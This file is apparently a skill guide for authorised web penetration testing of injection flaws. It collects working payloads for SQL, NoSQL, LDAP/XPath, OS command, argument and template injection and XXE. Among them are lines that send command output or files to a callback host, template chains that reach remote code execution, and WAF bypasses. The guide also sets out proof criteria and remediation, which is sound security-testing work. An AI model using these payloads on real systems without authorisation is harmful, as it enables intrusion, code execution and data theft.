---
name: web-injection
description: >-
  Hunt injection where untrusted input reaches an interpreter: SQLi, NoSQLi,
  LDAP/XPath, OS command and argument injection, server-side template injection and XXE, with
  detection probes, DBMS/engine fingerprinting, confirmation gates and RCE
  escalation. Use when a parameter, JSON field, header, filename, XML body or
  template value flows into a database, directory, shell, template engine or XML
  parser. SSRF, LFI, deserialization and uploads are in `web-server-side`; XSS is in
  `web-client-side`.
---

# Web Injection (A03) — input reaches an interpreter

One mental model: attacker-controlled input is concatenated into a query/command/
template/document that an interpreter then executes. Detection is always
probe → observe interpreter reaction → confirm by a second channel. Run
`methodology` first (marker discipline, body-diff, OOB-or-it-didn't-happen).

> **Confirm before you exploit, exfiltrate minimally, never run destructive
> payloads on production.** A `SLEEP`/OOB confirmation is proof; dumping the whole
> DB is not required and is a liability (see `methodology` data-minimization).

---

## SQL injection

**Detect** (manual first — a single quote, then balanced boolean, then time):
```
'                               → 500 / SQL error string = strong signal
' AND '1'='1   vs   ' AND '1'='2 → different responses = boolean injection
1' AND SLEEP(5)-- -             (MySQL)     1'; WAITFOR DELAY '0:0:5'--   (MSSQL, stacked)
1' AND 1=(SELECT 1 FROM pg_sleep(5))--     (Postgres)
1' AND 1=(SELECT CASE WHEN 1=1 THEN DBMS_PIPE.RECEIVE_MESSAGE('a',5) ELSE 1 END FROM dual)--  (Oracle)
```
Match the quoting/comment to the real context (string vs numeric; `-- -` for MySQL).
**Oracle note:** `DBMS_LOCK.SLEEP` is a *procedure* and cannot sit inside a SQL
expression — use the `DBMS_PIPE.RECEIVE_MESSAGE('<name>', <secs>)` *function* above
(it returns a number after blocking for the timeout, so it's valid inside a
`SELECT`/`CASE`). It needs `EXECUTE` on `SYS.DBMS_PIPE` (granted to `PUBLIC` on many
older installs); if revoked, fall back to a heavy-query oracle
(`AND 1=(SELECT COUNT(*) FROM all_objects a, all_objects b, all_objects c)`).
Error strings fingerprint the DBMS (`ORA-`, `PostgreSQL`, `SQLiteException`,
`MySQL syntax`). Only after a signal: `sqlmap -u URL --batch --level=2 --risk=2
--dbms=<detected> --dbs --threads=4` (ghauri is a lighter alternative).

**Modern variants that still pay:** ORM raw-fragment SQLi (Django `.extra()`/
`RawSQL` misuse, Sequelize, Rails `where("...#{x}")`; plus ORM-internal bugs such as
Django CVE-2024-42005 — `values()`/`values_list()` on a `JSONField` with attacker-
controlled JSON keys, fixed in 4.2.15 / 5.0.8); second-order (input
stored then used unsanitized in a later query, e.g. SOQL); time-based blind in a
GraphQL resolver; SQLi behind an OIDC/proxy backend. NoSQL operator injection is a
separate section below.

**WAF bypass:** `%09`/`%0a` whitespace, `/**/` comments, double-URL-encode, hex
literals, case variation, `UNION` → `UNI/**/ON`.

**Confirm / FP:** an error string alone is info; the finding is *data you
extracted or altered* (one confirmed row, boolean oracle, or time differential
reproduced with 3 distinct payloads). A library error that merely echoes your
quote is not injection — it may be input validation. Severity: data exfil = High,
full dump/modify = Critical.

## NoSQL injection

```
# JSON body operator injection (MongoDB/Mongoose) — auth bypass
{"username":{"$ne":null},"password":{"$ne":null}}
{"username":"admin","password":{"$gt":""}}
{"username":{"$regex":"^admin"}, ...}            # char-by-char extraction
# query-string form (framework URL-decodes into operators)
?username[$ne]=x&password[$ne]=x
# $where / mapReduce JS injection (server-side JS eval)
{"$where":"this.password.match(/^a/)"}
```
Signals: auth bypass, different result counts per operator, Mongo error text.
Dedicated NoSQL class; SQLi appears here only as adjacent context.

## LDAP & XPath injection

LDAP special chars `* ( ) \ NUL /`. Mind search-filter vs DN context and
parenthesis balancing / AND-OR logic.
```
# auth bypass (filter context)
*)(uid=*))(|(uid=*     user=*  pass=*
# blind attribute exfil (char-by-char), AD user/group enum
# XPath (XML-store auth): ' or '1'='1     ']|//user/*|//password['
```
Target: LDAP/AD-backed auth, corporate SSO with a directory, people-search APIs,
XML data stores. On non-AD directories, `{SSHA}`/`{CRYPT}` `userPassword` exfil.

## OS command injection

```
;id   | id   & whoami   $(id)   `id`   %0acurl http://OAST/a
# blind / OOB (no output reflected) — pair with time + OAST
;sleep 5   &&ping -c 5 OAST   $(curl http://OAST/$(whoami))
# windows: & whoami   | ping -n 5 OAST
```
Blind is the common case: **OOB callback or time delay is the proof** (per
`methodology`). RCE = Critical. When spaces are filtered, use `${IFS}`
(`ping${IFS}-c5${IFS}OAST`) or, only in bash, brace expansion (`{ping,-c5,OAST}`).

### Argument injection (no shell characters needed)

Your value becomes an **argument** of a program, so `;` and `|` do nothing. But a value that starts
with `-` is read as an **option**. Quoting (`escapeshellarg`, `shlex.quote`) does not stop this.

**Detect:** send `--version` or `--help` as the value. Version text, usage text or a new kind of error
means your value is read as an option. Look at features that call a tool: git import, archive or
backup, PDF or screenshot export, "test SSH connection", mail sending.
```
# CMD = a harmless callback such as: nslookup <tag>.OAST
git clone / fetch / ls-remote    --upload-pack=CMD;
ssh / scp / sftp                 -oProxyCommand=CMD
tar (creating an archive)        --checkpoint=1   and   --checkpoint-action=exec=CMD
zip                              -T   and   -TT CMD
find                             -exec CMD ;
headless Chrome                  --gpu-launcher=CMD
psql                             -o|CMD
curl (files only, no command)    -o /path   writes a file
                                 -T /etc/hostname http://OAST/   sends a file out
PHP mail() 5th parameter         -OQueueDirectory=/tmp -X/webroot/x.php   writes a log you control
                                 (PHPMailer before 5.2.18, CVE-2016-10033)
PHP-CGI on Windows               CVE-2024-4577: %AD is read as "-"  (before 8.1.29, 8.2.20, 8.3.8)
```
Lines with two options need two values that you control. More programs: SonarSource's *Argument
Injection Vectors* list. `git clone ext::…` is blocked by default in current git.

## Server-side template injection (SSTI)

**Detect** — math that only a server-side engine evaluates:
```
{{7*7}}   ${7*7}   #{7*7}   <%= 7*7 %>   {{7*'7'}}   ${{<%[%'"}}%\   (polyglot)
```
`49` (or `7777777` for `7*'7'`) renders = injection. The *context* matters: email
templates, PDF/report generators, CMS preview, error pages, name/profile fields
rendered server-side.

**Fingerprint then escalate** (engine-specific RCE — never fire blindly):
```
Jinja2 (Flask/Django):  {{ ''.__class__.__mro__[1].__subclasses__() }} → find Popen/os
  {{ cycler.__init__.__globals__.os.popen('id').read() }}   {{ self._TemplateReference__context.cycler... }}
Twig (Symfony):         {{ ['id']|filter('system') }}   {{ _self.env.registerUndefinedFilterCallback('exec')... }}
Freemarker (Java):      ${"freemarker.template.utility.Execute"?new()("id")}
ERB (Rails):            <%= `id` %>   <%= system('id') %>
Velocity / Smarty / Mako / Thymeleaf: engine-specific class-walker / php passthru
```
Confirm RCE via command output or OOB. SSTI→RCE = Critical. Distinguish from
client-side template injection (Angular/Vue) which is XSS → `web-client-side`.

## XML external entity (XXE)

```
# classic file read
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>
# SSRF via XXE (reach internal/metadata)
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
# blind / OOB — external parameter entity + attacker DTD (error-based exfil)
<!DOCTYPE r [<!ENTITY % e SYSTEM "http://OAST/evil.dtd"> %e;]>
# where XML hides: SVG upload, DOCX/PPTX/XLSX (unzip→document.xml), SOAP, SAML
#   assertion, RSS, any application/xml or +xml endpoint
```
Blind XXE = **OOB or it didn't happen**. Chains: XXE→LFI (read source/config),
XXE→SSRF (→ `web-server-side`), XXE→RCE (PHP `expect://`, or Adobe Commerce
CosmicSting CVE-2024-34102 nested-entity→RCE). Severity: file read = High, SSRF/RCE
= Critical.

---

## WAF / filter bypass (cross-class)

Encoding (URL, double-URL, unicode, HTML-entity, hex), comments/whitespace tricks,
case variation, split keywords, alternate content-types (`application/json` vs form,
multipart), parameter pollution (first-vs-last wins), and changing the injection
context (header/cookie/JSON vs query). A WAF 403 is a blocker, not a verdict — see
`methodology` Part 7.

## Validation gates (what counts as proof)

| Class | Proof |
|---|---|
| SQLi | extracted row / boolean oracle / 3-payload time differential |
| NoSQLi | auth bypassed or data returned that your account shouldn't see |
| cmdi | command output reflected or OOB callback |
| argument injection | OOB callback or a file you can read back; version text alone is only a signal |
| SSTI | arithmetic evaluated → then command output / OOB for RCE claim |
| XXE | file contents returned, or OOB DTD callback for blind |

## Remediation (concise)

Parameterized queries / prepared statements (never string-build SQL); allow-list
input types and reject operators in auth fields (NoSQL); escape LDAP/XPath
metacharacters; never pass user input to a shell — use arg arrays / avoid
`system()`; put `--` before user values and reject values that start with `-`;
sandbox or avoid user-controlled templates (logic-less engines);
disable DTD/external-entity resolution in the XML parser (`FEATURE_SECURE_PROCESSING`,
`disallow-doctype-decl`).

## Handoffs

- SSRF, LFI/path-traversal, deserialization, file-upload→RCE → `web-server-side`, which also
  has the "you have X, try Y" map from any foothold to RCE.
- XSS / client-side template injection → `web-client-side`.
- API-specific injection framing (GraphQL resolver SQLi, etc.) → `api-discovery-testing`.
- Verify-or-kill, OOB gate, WAF handling → `methodology`. Write-up → `reporting`.
